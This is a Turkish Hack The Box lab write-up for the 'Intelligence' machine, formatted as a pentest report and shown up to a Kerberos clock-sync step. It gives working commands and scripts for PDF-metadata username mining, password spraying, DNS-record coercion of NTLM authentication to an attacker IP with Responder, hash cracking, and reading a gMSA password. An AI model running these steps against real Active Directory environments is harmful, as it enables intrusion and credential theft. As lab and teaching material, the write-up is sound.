---
title: "Hack The Box — Intelligence Writeup (CRTP Formatlı Pentest Raporu)"
date: "2026-12-10"
tags: ["OSINT", "PDF Metadata Mining", "Password Spraying", "Coerced Authentication", "gMSA", "Constrained Delegation", "S4U2Proxy", "Kerberos Clock Skew", "CRTP"]
excerpt: "Web sitesindeki tarih kalıplı PDF dosyalarının brute-force ile keşfedilip metadata/içeriklerinden sızdırılan varsayılan parola ve kullanıcı listesiyle başlayan; bir zamanlanmış PowerShell betiğinin DNS kaydı manipülasyonuyla kimlik doğrulamaya zorlanması, Responder ile yakalanan hash'in kırılması, BloodHound'un ortaya çıkardığı ReadGMSAPassword zinciriyle bir gMSA hesabının ele geçirilmesi ve bu hesabın Constrained Delegation w/ Protocol Transition yetkisi üzerinden S4U2Self/S4U2Proxy ile Administrator'ı impersonate ederek Domain Controller'ın ele geçirilmesi."
read: "20 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir. Kerberos clock-skew sorunu nedeniyle tekrarlanan bazı denemeler (ör. `ntpdate -q` ile sorgu sonrası gerçek senkronizasyon gereksinimi) öğretici olduğu için korunmuştur; sadece anlamsız kopya komutlar (örn. aynı DNS kaydını iki kez eklemeye çalışma) kısaca özetlenmiştir. Hiçbir hash veya çıktı kısaltılmamıştır.

---

## 1. Executive Summary

Bu değerlendirmede `intelligence.htb` Active Directory ortamına karşı **sıfır kimlik bilgisiyle** başlanmış ve **Domain Controller üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

Saldırı zinciri, kurumsal web sitesinde tarih kalıplı (`YYYY-MM-DD-upload.pdf`) halka açık PDF dosyalarının bir brute-force script'iyle keşfedilmesiyle başlamıştır. Bu PDF'lerin metadata ve içeriklerinden hem **30 geçerli kullanıcı adı** hem de yeni hesaplar için kullanılan **varsayılan bir parola** sızdırılmıştır. Password spraying ile bir kullanıcı (`Tiffany.Molina`) ele geçirilmiş; bu hesapla erişilen bir SMB paylaşımında, belirli bir DNS kalıbına (`web*`) uyan sunuculara periyodik olarak **Windows Integrated Authentication** ile istek atan bir PowerShell betiği bulunmuştur. Bu betiğin davranışı, saldırgan kontrolündeki bir DNS kaydı eklenerek **zorlanmış kimlik doğrulamaya (coerced authentication)** çevrilmiş ve Responder ile bir yöneticinin (`Ted.Graves`) NTLMv2 hash'i yakalanıp kırılmıştır. BloodHound analizinde bu kullanıcının, bir **gMSA (Group Managed Service Account)** hesabının yönetilen parolasını okuma hakkına (`ReadGMSAPassword`) sahip olduğu görülmüş; bu hak **bloodyAD** ile istismar edilerek gMSA hesabının NT hash'i elde edilmiştir. Son olarak bu hesabın **Constrained Delegation w/ Protocol Transition** yetkisi, Kerberos'un **S4U2Self/S4U2Proxy** uzantıları kullanılarak Administrator kimliğini taklit etmek için istismar edilmiş ve Domain Controller'da tam kontrol sağlanmıştır.

**Kritiklik:** Kritik — zincir, hiçbir açık exploit kullanılmadan; yalnızca **halka açık belge sızıntısı, zayıf varsayılan parola politikası, bir otomasyon betiğinin güvensiz kimlik doğrulama davranışı ve Kerberos delegasyon yanlış yapılandırması** üzerinden Domain Admin'e ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC.intelligence.htb` |
| IP | `10.129.146.164` |
| Domain | `intelligence.htb` |
| İşletim Sistemi | Windows Server 2019 (Build 17763) |
| Rolü | Domain Controller + IIS Web Sunucusu |
| Başlangıç Erişimi | Yok (unauthenticated) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[Web sitesi — /documents/*.pdf] → tarih kalıplı dosya adlandırması keşfedildi
      │ brute-force script (findpdf.py)
      ▼
[PDF metadata + içerik madenciliği] → 30 kullanıcı adı + varsayılan parola sızdırıldı
      │ kerbrute userenum (doğrulama) + password spray
      ▼
[Tiffany.Molina:NewIntelligenceCorpUser9876] → SMB erişimi → USER FLAG
      │ IT paylaşımı → downdetector.ps1 (zamanlanmış betik) bulundu
      ▼
[DNS kaydı ekleme (web01 → saldırgan IP) + Responder] → betik tetiklendi
      │
      ▼
[Ted.Graves NTLMv2 hash yakalandı] → hashcat (rockyou.txt)
      │
      ▼
[Ted.Graves:Mr.Teddy] → BloodHound analizi
      │ Ted.Graves ∈ ITSUPPORT → ReadGMSAPassword → svc_int$ (gMSA)
      ▼
[bloodyAD ile gMSA NT hash okundu] (gMSADumper LDAPS olmadan başarısız oldu)
      │ Kerberos clock-skew engeli aşıldı (ntpdate)
      ▼
[impacket-findDelegation] → svc_int$: Constrained Delegation w/ Protocol Transition → WWW/dc.intelligence.htb
      │
      ▼
[S4U2Self + S4U2Proxy — Administrator impersonate edildi]
      │
      ▼
[impacket-wmiexec (Administrator ccache)] → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.146.164 -oN nmap.txt
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-10 04:46 -0500
Nmap scan report for 10.129.146.164
Host is up (0.22s latency).
Not shown: 65517 filtered tcp ports (no-response)
PORT      STATE SERVICE           VERSION
53/tcp    open  domain            Simple DNS Plus
80/tcp    open  http              Microsoft IIS httpd 10.0
|_http-title: Intelligence
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-12-10 16:46:58Z)
135/tcp   open  msrpc             Microsoft Windows RPC
139/tcp   open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp   open  ldap              Microsoft Windows Active Directory LDAP (Domain: intelligence.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl?
3268/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: intelligence.htb, Site: Default-First-Site-Name)
3269/tcp  open  globalcatLDAPssl?
9389/tcp  open  mc-nmf            .NET Message Framing
49667/tcp open  msrpc             Microsoft Windows RPC
49691/tcp open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
49692/tcp open  msrpc             Microsoft Windows RPC
49711/tcp open  msrpc             Microsoft Windows RPC
49769/tcp open  msrpc             Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Domain Controller + web sunucusu. `80/tcp`'deki IIS sitesine odaklanıldı.

```bash
nxc smb 10.129.146.164
echo "10.129.146.164 DC DC.intelligence.htb intelligence.htb" >> /etc/hosts
nxc smb 10.129.146.164 -u '' -p ''
```
```text
SMB         10.129.146.164  445    DC               [+] intelligence.htb\:
```

LDAP ve SMB'de anonim bağlanma kısmi olarak mümkün ama gerçek bir bind olmadan arama (search) işlemleri reddediliyor:

```bash
ldapsearch -x -H ldap://10.129.146.164 -b "DC=intelligence,DC=htb"
```
```text
result: 1 Operations error
text: 000004DC: LdapErr: DSID-0C090A5C, comment: In order to perform this operation a successful bind must be completed on the connection., data 0, v4563
```

Bu yol tıkandığı için web tarafına yöneldik.

---

### 4.2 Bulgu #1 — Web Sitesinde Tahmin Edilebilir Dosya Adlandırması (CWE-200: Information Exposure)

```bash
feroxbuster -u http://intelligence.htb -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -o çıktı.txt
```

```text
200      GET      209l      800w    48542c http://intelligence.htb/documents/2020-12-15-upload.pdf
200      GET      208l      768w    47856c http://intelligence.htb/documents/2020-01-01-upload.pdf
301      GET        2l       10w      157c http://intelligence.htb/documents => http://intelligence.htb/documents/
403      GET       29l       92w     1233c http://intelligence.htb/documents/
[####################] - 75s    53185/53185   0s      found:16      errors:0
```

**Gözlem:** `/documents/` klasörünün listelemesi `403 Forbidden` ile engellenmiş, ancak içindeki dosyalara **doğrudan adıyla** erişilebiliyor. İki örnek dosya adı (`2020-12-15-upload.pdf`, `2020-01-01-upload.pdf`) net bir kalıp (`YYYY-MM-DD-upload.pdf`) gösteriyor — bu da sitede **bağlantısı verilmemiş** başka PDF'lerin de aynı isimlendirmeyle var olabileceğine işaret ediyor.

**Kalıbı brute-force eden Python script'i:**
```python
import datetime
import requests

t = datetime.datetime(2020, 1, 1)
end = datetime.datetime(2021, 7, 4)

while True:
    url = t.strftime("http://intelligence.htb/documents/%Y-%m-%d-upload.pdf")
    resp = requests.get(url)
    if resp.status_code == 200:
        print(url)
    t = t + datetime.timedelta(days=1)
    if t >= end:
        break
```

```bash
python3 findpdf.py
```
```text
http://intelligence.htb/documents/2020-01-01-upload.pdf
http://intelligence.htb/documents/2020-01-02-upload.pdf
http://intelligence.htb/documents/2020-01-04-upload.pdf
http://intelligence.htb/documents/2020-01-10-upload.pdf
http://intelligence.htb/documents/2020-01-20-upload.pdf
http://intelligence.htb/documents/2020-01-22-upload.pdf
http://intelligence.htb/documents/2020-01-23-upload.pdf
http://intelligence.htb/documents/2020-01-25-upload.pdf
http://intelligence.htb/documents/2020-01-30-upload.pdf
http://intelligence.htb/documents/2020-02-11-upload.pdf
http://intelligence.htb/documents/2020-02-17-upload.pdf
http://intelligence.htb/documents/2020-02-23-upload.pdf
http://intelligence.htb/documents/2020-02-24-upload.pdf
http://intelligence.htb/documents/2020-02-28-upload.pdf
http://intelligence.htb/documents/2020-03-04-upload.pdf
http://intelligence.htb/documents/2020-03-05-upload.pdf
http://intelligence.htb/documents/2020-03-12-upload.pdf
http://intelligence.htb/documents/2020-03-13-upload.pdf
http://intelligence.htb/documents/2020-03-17-upload.pdf
http://intelligence.htb/documents/2020-03-21-upload.pdf
http://intelligence.htb/documents/2020-04-02-upload.pdf
http://intelligence.htb/documents/2020-04-04-upload.pdf
http://intelligence.htb/documents/2020-04-15-upload.pdf
http://intelligence.htb/documents/2020-04-23-upload.pdf
http://intelligence.htb/documents/2020-05-01-upload.pdf
http://intelligence.htb/documents/2020-05-03-upload.pdf
http://intelligence.htb/documents/2020-05-07-upload.pdf
http://intelligence.htb/documents/2020-05-11-upload.pdf
http://intelligence.htb/documents/2020-05-17-upload.pdf
http://intelligence.htb/documents/2020-05-20-upload.pdf
http://intelligence.htb/documents/2020-05-21-upload.pdf
http://intelligence.htb/documents/2020-05-24-upload.pdf
http://intelligence.htb/documents/2020-05-29-upload.pdf
http://intelligence.htb/documents/2020-06-02-upload.pdf
http://intelligence.htb/documents/2020-06-03-upload.pdf
http://intelligence.htb/documents/2020-06-04-upload.pdf
http://intelligence.htb/documents/2020-06-07-upload.pdf
http://intelligence.htb/documents/2020-06-08-upload.pdf
http://intelligence.htb/documents/2020-06-12-upload.pdf
http://intelligence.htb/documents/2020-06-14-upload.pdf
http://intelligence.htb/documents/2020-06-15-upload.pdf
http://intelligence.htb/documents/2020-06-21-upload.pdf
http://intelligence.htb/documents/2020-06-22-upload.pdf
http://intelligence.htb/documents/2020-06-25-upload.pdf
http://intelligence.htb/documents/2020-06-26-upload.pdf
http://intelligence.htb/documents/2020-06-28-upload.pdf
http://intelligence.htb/documents/2020-06-30-upload.pdf
http://intelligence.htb/documents/2020-07-02-upload.pdf
http://intelligence.htb/documents/2020-07-06-upload.pdf
http://intelligence.htb/documents/2020-07-08-upload.pdf
http://intelligence.htb/documents/2020-07-20-upload.pdf
http://intelligence.htb/documents/2020-07-24-upload.pdf
http://intelligence.htb/documents/2020-08-01-upload.pdf
http://intelligence.htb/documents/2020-08-03-upload.pdf
http://intelligence.htb/documents/2020-08-09-upload.pdf
```

---

### 4.3 Bulgu #2 — PDF Metadata/İçerik Madenciliği: Kullanıcı Listesi ve Varsayılan Parola Sızıntısı

Script'i, her PDF'in **`/Creator`** metadata alanını (genelde oluşturan kullanıcının adını içerir) toplayacak ve belirli anahtar kelimeleri (parola, hesap vb.) içeren sayfa metnini yazdıracak şekilde genişlettik:

```python
#!/usr/bin/env python3

import datetime
import io
from PyPDF2 import PdfReader
import requests

t = datetime.datetime(2020, 1, 1)
end = datetime.datetime(2021, 7, 4)
keywords = ['user', 'password', 'account', 'intelligence', 'htb', 'login', 'service', 'new']
users = set()

while True:
    url = t.strftime("http://intelligence.htb/documents/%Y-%m-%d-upload.pdf")
    resp = requests.get(url)
    if resp.status_code == 200:
        with io.BytesIO(resp.content) as data:
            pdf = PdfReader(data)
            users.add(pdf.metadata['/Creator'])
            for page in range(len(pdf.pages)):
                text = pdf.pages[page].extract_text()
                if any([k in text.lower() for k in keywords]):
                    print(f'==={url}===\n{text}')
    t = t + datetime.timedelta(days=1)
    if t >= end:
        break

with open('users', 'w') as f:
    f.write('\n'.join(users))
```

```bash
python3 findpdf.py
```
```text
===http://intelligence.htb/documents/2020-06-04-upload.pdf===
New Account Guide
Welcome to Intelligence Corp!
Please login using your username and the default password of:
NewIntelligenceCorpUser9876
After logging in please change your password as soon as possible.

===http://intelligence.htb/documents/2020-12-30-upload.pdf===
Internal IT Update
There has recently been some outages on our web servers. Ted has gotten a
script in place to help notify us if this happens again.
Also, after discussion following our recent security audit we are in the process
of locking down our service accounts.
```

**Etki:** İki kritik bilgi sızdırıldı: **(1)** Yeni hesaplar için varsayılan parola **`NewIntelligenceCorpUser9876`**, **(2)** "Ted" adlı bir IT çalışanının bir izleme betiği kurduğu bilgisi (bu, ilerleyen bulgumuzun habercisi).

```bash
cat users
```
```text
Danny.Matthews
Thomas.Hall
Teresa.Williamson
Richard.Williams
David.Wilson
John.Coleman
Brian.Baker
Nicole.Brock
Veronica.Patel
Stephanie.Young
Thomas.Valenzuela
Jason.Patterson
Ian.Duncan
Kelly.Long
Brian.Morris
Samuel.Richardson
William.Lee
Tiffany.Molina
Jose.Williams
Jessica.Moody
David.Reed
Jennifer.Thomas
Scott.Scott
Anita.Roberts
Kaitlyn.Zimmerman
David.Mcbride
Daniel.Shelton
Jason.Wright
Darryl.Harris
Travis.Evans
```

**Neden önemli:** PDF'lerin `/Creator` alanı, dosyayı oluşturan Microsoft Office/Windows hesabının kullanıcı adını otomatik olarak gömer — bu, farkında olmadan **30 geçerli domain kullanıcı adını** doğrudan bize veriyor.

---

### 4.4 Bulgu #3 — Kerberos ile Kullanıcı Adı Doğrulama ve Password Spraying

```bash
kerbrute --dc 10.129.146.164 --domain intelligence.htb userenum users
```
```text
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Danny.Matthews@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Thomas.Hall@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 David.Wilson@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Nicole.Brock@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Brian.Baker@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Stephanie.Young@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Veronica.Patel@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 John.Coleman@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Richard.Williams@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Teresa.Williamson@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Thomas.Valenzuela@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Ian.Duncan@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Jason.Patterson@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Brian.Morris@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Kelly.Long@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Samuel.Richardson@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Tiffany.Molina@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 William.Lee@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Jessica.Moody@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Jose.Williams@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 David.Reed@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Scott.Scott@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 David.Mcbride@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Daniel.Shelton@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Jason.Wright@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Kaitlyn.Zimmerman@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Jennifer.Thomas@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Darryl.Harris@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Travis.Evans@intelligence.htb
2026/12/10 05:18:59 >  [+] VALID USERNAME:	 Anita.Roberts@intelligence.htb
2026/12/10 05:18:59 >  Done! Tested 30 usernames (30 valid) in 0.413 seconds
```

30 kullanıcının **tamamı** geçerli çıktı — tüm liste PDF madenciliğinden doğru elde edilmiş.

```bash
nxc smb 10.129.146.164 -u users -p NewIntelligenceCorpUser9876 --continue-on-success
```
```text
SMB         10.129.146.164  445    DC               [-] intelligence.htb\Danny.Matthews:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
...
SMB         10.129.146.164  445    DC               [+] intelligence.htb\Tiffany.Molina:NewIntelligenceCorpUser9876
...
```

**Etki:** 30 kullanıcıdan sadece biri (`Tiffany.Molina`) hâlâ varsayılan parolayı kullanıyordu — ama bu, ilk erişim için yeterliydi.

---

### 4.5 SMB Paylaşım Keşfi ve User Flag

```bash
smbmap -H 10.129.146.164 -u Tiffany.Molina -p NewIntelligenceCorpUser9876
```
```text
[+] IP: 10.129.146.164:445	Name: DC                  	Status: Authenticated
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	IPC$                                              	READ ONLY	Remote IPC
	IT                                                	READ ONLY	
	NETLOGON                                          	READ ONLY	Logon server share
	SYSVOL                                            	READ ONLY	Logon server share
	Users                                             	READ ONLY
```

```bash
smbclient //10.129.146.164/Users -U Tiffany.Molina NewIntelligenceCorpUser9876
```
```text
smb: \> cd Tiffany.Molina
smb: \Tiffany.Molina\> cd Desktop
smb: \Tiffany.Molina\Desktop\> ls
  user.txt                           AR       34  Thu Dec 10 11:44:01 2026
smb: \Tiffany.Molina\Desktop\> get user.txt
```

```bash
cat user.txt
```
```text
b1f6dfba9e6986178b906da02975aea9
```

---

### 4.6 Bulgu #4 — IT Paylaşımında Zorlanmış Kimlik Doğrulama Vektörü (CWE-294)

```bash
smbclient //10.129.146.164/IT -U Tiffany.Molina NewIntelligenceCorpUser9876
```
```text
smb: \> ls
  downdetector.ps1                    A     1046  Sun Apr 18 20:50:55 2021
smb: \> get downdetector.ps1
```

```bash
cat downdetector.ps1
```
```powershell
# Check web server status. Scheduled to run every 5min
Import-Module ActiveDirectory
foreach($record in Get-ChildItem "AD:DC=intelligence.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=intelligence,DC=htb" | Where-Object Name -like "web*")  {
try {
$request = Invoke-WebRequest -Uri "http://$($record.Name)" -UseDefaultCredentials
if(.StatusCode -ne 200) {
Send-MailMessage -From 'Ted Graves <Ted.Graves@intelligence.htb>' -To 'Ted Graves <Ted.Graves@intelligence.htb>' -Subject "Host: $($record.Name) is down"
}
} catch {}
}
```

**Betiğin ne yaptığı:**
1. Active Directory'nin DNS bölgesinden (`web*` ile başlayan) **tüm kayıtları** çekiyor.
2. Her birine **`Invoke-WebRequest -UseDefaultCredentials`** ile (geçerli Windows oturum kimliğiyle, otomatik NTLM/Kerberos kimlik doğrulaması göndererek) bir HTTP isteği atıyor.
3. 200 dönmezse e-posta gönderiyor; yorumunda bunun **5 dakikada bir, zamanlanmış görev olarak** çalıştığı belirtiliyor.

**Neden kritik zafiyet:** `-UseDefaultCredentials`, hedefin **kim olduğuna bakmaksızın** oturum kimliğini gönderir. Eğer DNS'e `web` ile başlayan **yeni bir kayıt** eklersek (ve bu kaydı kendi IP'mize işaret ettirirsek), betik (muhtemelen `Ted.Graves`'in zamanlanmış görev bağlamında çalışıyor) **bizim sunucumuza** bağlanıp kendiliğinden NTLM kimlik doğrulaması gönderecek — bu klasik bir **coerced authentication** senaryosu.

---

### 4.7 Bulgu #5 — DNS Kaydı Enjeksiyonu ve Responder ile Hash Yakalama

**Responder'ı dinlemeye al:**
```bash
responder -I tun0
```

**Saldırgan kontrolündeki bir DNS kaydı ekle (`web*` kalıbına uyacak şekilde):**
```bash
python3 /home/kali/krbrelayx/dnstool.py -u 'intelligence.htb\Tiffany.Molina' -p 'NewIntelligenceCorpUser9876' -a add -r 'web01' -d 10.10.14.24 10.129.146.164
```
```text
[-] Connecting to host...
[-] Binding to host
[+] Bind OK
[-] Adding new record
[+] LDAP operation completed successfully
```

> Aynı komut yanlışlıkla ikinci kez çalıştırıldığında beklenen bir uyarı alındı: `[!] Record already exists and points to 10.10.14.24. Use --action modify to overwrite or --allow-multiple to override this` — kayıt zaten başarıyla eklenmişti, bu sadece gereksiz bir tekrardı.

**Neden `dnstool.py` kullanıldı:** `Tiffany.Molina`'nın kimlik bilgileriyle kimliği doğrulanmış bir LDAP bağlantısı üzerinden, Active Directory entegre DNS bölgesine **yeni bir A kaydı** eklenebiliyor — bu, normal bir domain kullanıcısının genelde sahip olduğu bir yetki (varsayılan DNS yapılandırmasında `Authenticated Users` kayıt ekleyebilir).

**Bir süre bekledikten sonra (zamanlanmış görevin 5 dakikalık döngüsü tetiklendiğinde) Responder'da yakalanan hash:**

```text
[HTTP] NTLMv2 Client   : 10.129.146.164
[HTTP] NTLMv2 Username : intelligence\Ted.Graves
[HTTP] NTLMv2 Hash     : Ted.Graves::intelligence:1e298a87e41b214f:DA2C62BF092C3C5850E5DFFA971DC3C6:0101000000000000861E7086CC88DD01F6178A41A18744690000000002000800410051004400320001001E00570049004E002D003600480047003500530032004C0032004B0045004E000400140041005100440032002E004C004F00430041004C0003003400570049004E002D003600480047003500530032004C0032004B0045004E002E0041005100440032002E004C004F00430041004C000500140041005100440032002E004C004F00430041004C000800300030000000000000000000000000200000E28DF265E93EA1F8A012897688812FDB4A435C95FF16BF5C378879E8910536860A001000000000000000000000000000000000000900360048005400540050002F00770065006200300031002E0069006E00740065006C006C006900670065006E00630065002E006800740062000000000000000000
```

**Etki:** Kimliği doğrulanmış olarak çalışan görev, DNS'in çözdüğü `web01` (artık bizim IP'miz) adresine HTTP isteği atarken **`Ted.Graves`** kullanıcısının NTLMv2 hash'ini bize gönderdi — tamamen pasif bir şekilde, hiçbir exploit çalıştırmadan.

---

### 4.8 Hash Kırma

```bash
echo 'Ted.Graves::intelligence:1e298a87e41b214f:DA2C62BF092C3C5850E5DFFA971DC3C6:0101000000000000861E7086CC88DD01F6178A41A18744690000000002000800410051004400320001001E00570049004E002D003600480047003500530032004C0032004B0045004E000400140041005100440032002E004C004F00430041004C0003003400570049004E002D003600480047003500530032004C0032004B0045004E002E0041005100440032002E004C004F00430041004C000500140041005100440032002E004C004F00430041004C000800300030000000000000000000000000200000E28DF265E93EA1F8A012897688812FDB4A435C95FF16BF5C378879E8910536860A001000000000000000000000000000000000000900360048005400540050002F00770065006200300031002E0069006E00740065006C006C006900670065006E00630065002E006800740062000000000000000000' > ted_graves_hash
```

```bash
hashcat -m 5600 ted_graves_hash /usr/share/wordlists/rockyou.txt
```

```text
TED.GRAVES::intelligence:1e298a87e41b214f:da2c62bf092c3c5850e5dffa971dc3c6:0101000000000000861e7086cc88dd01f6178a41a18744690000000002000800410051004400320001001e00570049004e002d003600480047003500530032004c0032004b0045004e000400140041005100440032002e004c004f00430041004c0003003400570049004e002d003600480047003500530032004c0032004b0045004e002e0041005100440032002e004c004f00430041004c000500140041005100440032002e004c004f00430041004c000800300030000000000000000000000000200000e28df265e93ea1f8a012897688812fdb4a435c95ff16bf5c378879e8910536860a001000000000000000000000000000000000000900360048005400540050002f00770065006200300031002e0069006e00740065006c006c006900670065006e00630065002e006800740062000000000000000000:Mr.Teddy

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: TED.GRAVES::intelligence:1e298a87e41b214f:da2c62bf0...000000
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

**Kırılan parola:** `Ted.Graves:Mr.Teddy`

---

### 4.9 Bulgu #6 — BloodHound: ReadGMSAPassword Zinciri

```bash
bloodhound-python -d intelligence.htb -u 'Ted.Graves' -p 'Mr.Teddy' -ns 10.129.146.164 -c all --zip
```
```text
INFO: Found AD domain: intelligence.htb
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Found 1 computers
INFO: Found 43 users
INFO: Found 55 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Compressing output into 20261210053521_bloodhound.zip
```

**Not:** Burada da clock-skew hatası görüldü (DC ve Kali arasında saat farkı var) — araç NTLM'e düşerek toplamaya devam etti, ama bu sorun ilerleyen Kerberos işlemlerinde tekrar karşımıza çıkacak.

BloodHound analizi şu zinciri ortaya çıkardı:

> **`Ted.Graves`, `ITSUPPORT` grubunun üyesi.** **`ITSUPPORT`** grubu, **`SVC_INT$`** adlı bir **gMSA (Group Managed Service Account)** üzerinde **`ReadGMSAPassword`** yetkisine sahip.

**Neden bu önemli:** gMSA hesapları, parolalarını AD tarafından otomatik rotasyonla yönetilen, normalde kimsenin okuyamadığı servis hesaplarıdır. `ReadGMSAPassword` hakkı, bu yönetilen parolayı (`msDS-ManagedPassword` özniteliği üzerinden) okumaya izin veriyor — bu, bir Kerberoasting veya Golden Ticket'tan çok daha "temiz" bir yetki yükseltme yolu çünkü hash doğrudan AD'den okunuyor, kırılması gerekmiyor.

---

### 4.10 Bulgu #7 — gMSA Parolasının Okunması (Araç Kısıtlaması ve Çözümü)

**İlk deneme — `gMSADumper` (başarısız, sadece okuyucuları listeliyor):**
```bash
python3 gMSADumper.py -u 'Ted.Graves' -p 'Mr.Teddy' -d intelligence.htb -l 10.129.146.164
```
```text
Unable to start a TLS connection. Is LDAPS enabled? Only ACLs will be listed and not ms-DS-ManagedPassword.

Users or groups who can read password for svc_int$:
 > DC$
 > itsupport
```

**Neden başarısız:** `gMSADumper`, `msDS-ManagedPassword` özniteliğini okumak için **LDAPS (şifreli LDAP, 636/tcp)** bağlantısı kullanmayı deniyor. Bu ortamda LDAPS düzgün yapılandırılmamış/erişilemez olduğundan araç sadece kimlerin okuma izni olduğunu listeleyebiliyor, asıl parolayı çekemiyor.

**Çözüm — `bloodyAD` (NTLM-signed LDAP kullanıyor, LDAPS'e ihtiyaç duymuyor):**
```bash
bloodyad --host 10.129.146.164 -d intelligence.htb -u 'Ted.Graves' -p 'Mr.Teddy' get object 'SVC_INT$' --attr msDS-ManagedPassword
```

```text
distinguishedName: CN=svc_int,CN=Managed Service Accounts,DC=intelligence,DC=htb
msDS-ManagedPassword.NT: be1e46cf2b5aab1403149cc21e3c9260
msDS-ManagedPassword.B64ENCODED: 0NJCyD4rKzoOfGrcSZVWh++B5bCINdZLtW+HJLLEAfwcA2qQDTGvMm/tT7DU1mQ95vqjxSBWpyMijuz2VHlKojE2596lCP83iaBY2fe82nX9U6J5xgB6NxPsXm6teIOwaJhfhitHdtnevCA0PID255KTBcGSHdKfKHsCke6YLwk/cIPG9iUUBpD62mBa+iNjtp2H3YGOhGYpsnImxuhZR782StO2R04uSLr7aBoIJMNyHf7Qdl960kgHwi1dqomPZ54JlIl9i/RxzIMkciLQj+vmDQAMMwwv4PmSpLvnU8rtoKvhcfyIe0r49cffTT3VTmBH4ZtJY+9GHBM+fEXPEQ==
```

**Etki:** `svc_int$` gMSA'sının NT hash'i elde edildi: **`be1e46cf2b5aab1403149cc21e3c9260`**

---

### 4.11 Bulgu #8 — Kerberos Clock Skew Engeli ve Çözümü

```bash
impacket-getTGT intelligence.htb/SVC_INT$ -hashes :be1e46cf2b5aab1403149cc21e3c9260
```
```text
Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Denenen ama tek başına yetersiz kalan adımlar:**
```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.146.164
```
```text
Thu Dec 10 12:40:56 EST 2026
```
```bash
impacket-getTGT intelligence.htb/SVC_INT$ -hashes :be1e46cf2b5aab1403149cc21e3c9260
```
```text
Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Neden `rdate` yetmedi:** `rdate`, zamanı sorgulayıp **ekrana yazdırıyor** ama sistem saatini her zaman güvenilir şekilde kalıcı olarak ayarlamıyor; benzer şekilde salt-sorgu modunda çalışan `ntpdate -q` da sadece farkı **gösteriyor**, sistemin saatini **değiştirmiyor**:
```bash
ntpdate -q 10.129.146.164
```
```text
2026-12-10 12:41:16.224967 (-0500) +25228.018652 +/- 0.063043 10.129.146.164 s1 no-leap
```

**Kalıcı çözüm — zaman senkronizasyon servisini (VirtualBox Guest Additions saat senkronizasyonu dahil) durdurup `ntpdate`'i sorgu değil, gerçek senkronizasyon modunda çalıştırmak:**
```bash
sudo service virtualbox-guest-utils stop
ntpdate 10.129.146.164
```
```text
2026-12-10 12:41:46.372232 (-0500) +25228.034483 +/- 0.062705 10.129.146.164 s1 no-leap
CLOCK: time stepped by 25228.034483
```

